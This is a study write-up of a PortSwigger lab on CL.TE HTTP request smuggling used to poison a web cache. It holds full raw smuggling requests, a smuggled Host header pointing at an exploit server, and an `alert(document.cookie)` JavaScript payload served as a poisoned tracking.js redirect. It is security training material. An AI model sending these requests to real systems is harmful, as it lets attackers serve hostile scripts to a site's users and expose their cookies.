# [Exploiting HTTP request smuggling to perform web cache poisoning](https://portswigger.net/web-security/request-smuggling/exploiting/lab-perform-web-cache-poisoning)

**Goal:** Poison the cache so that a request for a JavaScript file
returns a redirect to my exploit server. The exploit server runs
`alert(document.cookie)`.

---

## 1. In short

Two servers disagree about where my request ends.
I hide a second request in that gap.
The hidden request makes a cached JS file redirect to my site.

---

## 2. Why the bug exists (CL.TE)

There are two servers:

- **Front-end** -> uses the **Content-Length** header.
  It does **not** understand chunked encoding. It also **caches**.
- **Back-end** -> uses the **Transfer-Encoding: chunked** header.

So I send ONE request with **both** headers.
Each server trusts a different one. That gap is the whole attack.

> Memory hook: **C**ontent-**L**ength = front, **T**ransfer-**E**ncoding = back.
> This is a **CL.TE** desync.

---

## 3. Burp setup (do this first)

- [ ] Switch Repeater to **HTTP/1**.
      Inspector panel -> **Request attributes** -> change protocol.
      (The intended solution only works in HTTP/1.)
- [ ] Turn **off** auto-update Content-Length for testing.

```
POST / HTTP/1.1
Host: xxx.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 6
Transfer-Encoding: chunked

3
qwe
X
```

- this gives back a timeout
- Turn **on** auto-update Content-Length, so it will calculate it for you.
- then:

```
POST / HTTP/1.1
Host: xxx.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 99
Transfer-Encoding: chunked

0

GET /qweasd HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 3

x=
```

- and then an original `/` request, this should give back `404`

---

## 4. The attack flow (big picture)

```mermaid
flowchart TD
    A[Attacker: POST with CL + TE] --> B[Front-end reads Content-Length, forwards all]
    B --> C[Back-end reads chunked, stops at the 0]
    C --> D[Smuggled GET /post/next left in the queue, Host = exploit server]
    D --> E[Next request for tracking.js glues onto it]
    E --> F[tracking.js receives the redirect as its answer]
    F --> G[Front-end caches that redirect]
    G --> H[Victim loads page, browser runs alert document.cookie]
```

---

## 5. Step by step

### Step 1: Find the redirect trick

Open a blog post -> click **"Next post"**.
That hits `/post/next?postId=...`, which replies with a **redirect**.
The redirect URL is built from the **Host header**.

So if I control the Host, I control where it redirects. That is the key.

### Step 2: Test the smuggle

Send this in Repeater (`Host: duck.quack` is just a test):

```http
POST / HTTP/1.1
Host: xxx.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 129
Transfer-Encoding: chunked

0

GET /post/next?postId=6 HTTP/1.1
Host: duck.quack
Content-Type: application/x-www-form-urlencoded
Content-Length: 3

x=
```

**Why it works:**

- Front-end sees `Content-Length: 129` (might be different number) -> forwards everything.
- Back-end sees chunked -> the `0` means "body done".
- The `GET /post/next...` after the `0` is now **leftover**.
- It waits as the start of the _next_ request.

### Step 3: Build the exploit file

On the **exploit server**, make a file at path `/post`:

- **Content type:** `text/javascript`
- **Body:**

```js
alert(document.cookie);
```

### Step 4: Poison the cache (the real attack)

Same request, but now `Host` = **my exploit server**.
Note the Content-Length is **different** because the exploit
hostname.

```http
POST / HTTP/1.1
Host: xxx.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 149
Transfer-Encoding: chunked

0

GET /post/next?postId=6 HTTP/1.1
Host: exploit-yyy.exploit-server.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 3

x=
```

### Step 5: Fetch the JS file right after

```http
GET /resources/js/tracking.js HTTP/2
Host: xxx.web-security-academy.net
...
```

If it worked, the answer to **tracking.js** is a **redirect** `302` to my
exploit server. The front-end **caches** that answer.

### Step 6: Confirm

Send the `tracking.js` request a few more times.
If every answer is the redirect -> the cache is **poisoned**.
Open the homepage -> lab solved.

---

## 6. Things that might trip you up

- **Content-Length must be exact.**
  It counts the smuggled part byte-for-byte. Wrong number = fail.
  -> Let the built in **auto-update** `Content-Length` fix it.
  -> The number changes when the hostname length changes.

- **Still on HTTP/2?** The desync won't work. Switch to **HTTP/1**.

- **Nothing happening?**
  The victim user only requests "every few POST requests".
  **Repeat the Step 4 -> Step 5 pair a few times** to catch the timing.

- **Line endings matter.** Each header line ends in `\r\n`.
  Don't add or drop blank lines.

---

## 7. 30-second recall version

1. CL.TE = front trusts Content-Length, back trusts chunked.
2. Hide a `GET /post/next` with `Host: exploit-server` after a `0` chunk.
3. That redirect gets served as the answer to `tracking.js`.
4. Front-end caches it. Victim gets redirected. `alert(document.cookie)`.
